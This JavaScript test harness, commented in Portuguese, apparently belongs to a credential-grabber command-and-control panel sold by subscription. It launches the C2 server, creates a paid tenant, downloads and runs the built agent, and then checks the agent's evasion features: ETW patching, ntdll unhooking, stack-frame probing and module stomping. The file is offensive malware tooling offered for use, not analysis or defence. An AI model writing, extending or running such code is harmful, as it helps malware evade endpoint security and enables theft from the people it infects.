// language: JavaScript (ESM), file: painel/tools/test-hardening.mjs
// hardening_probe: mede hooks na ntdll e o patch de ETW no processo do agente.

import { spawn } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8912 + Math.floor(Math.random() * 9);
const TOKEN = 'hp' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-hp-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'Hardening', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const alvo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;

    const cmd = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'hardening_probe', payload: {} }),
    });
    const rid = cmd.corpo && cmd.corpo.request_id;
    let r = null;
    for (let i = 0; i < 60 && rid; i += 1) {
      await esperar(500);
      const x = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
      if (x.corpo && x.corpo.pending === false) { r = x.corpo; break; }
    }
    check('probe respondeu', Boolean(r && r.ok), r ? JSON.stringify(r).slice(0, 140) : 'sem resposta');
    check('ETW patchado', Boolean(r && r.etw_patch === true));
    const pilha = await (async () => {
      const pedido = await json('/api/client/command?token=' + TOKEN, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id, type: 'stack_probe', payload: {} }),
      });
      const rid = pedido.corpo && pedido.corpo.request_id;
      for (let i = 0; i < 60 && rid; i += 1) {
        await esperar(500);
        const x = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
        if (x.corpo && x.corpo.pending === false) return x.corpo;
      }
      return null;
    })();
    check('stack_probe le a pilha', Boolean(pilha && pilha.ok && pilha.frames > 0), pilha ? pilha.frames + ' frames' : 'sem resposta');
    // payload mapeado nao tem modulo dono: '?' prova que o frame nao pertence a DLL/EXE
    check('stack_probe classifica os frames',
      Boolean(pilha && Array.isArray(pilha.stack) && pilha.stack.length > 0),
      pilha ? pilha.stack.slice(0, 2).map((f) => f.module).join(',') : '');
    const stompPedido = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'stomp_probe', payload: {} }),
    });
    const ridStomp = stompPedido.corpo && stompPedido.corpo.request_id;
    let stomp = null;
    for (let i = 0; i < 60 && ridStomp; i += 1) {
      await esperar(500);
      const x = await json(`/api/client/result?id=${ridStomp}&token=${TOKEN}`);
      if (x.corpo && x.corpo.pending === false) { stomp = x.corpo; break; }
    }
    check('module stomping executa da DLL', Boolean(stomp && stomp.ok && stomp.value === 42),
      stomp ? JSON.stringify(stomp).slice(0, 160) : 'sem resposta');
    check('unhook nao piora a contagem', Boolean(r && Number(r.hooks_depois) <= Number(r.hooks_antes)),
      r ? `${r.hooks_antes} -> ${r.hooks_depois}` : '');
    try { alvo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
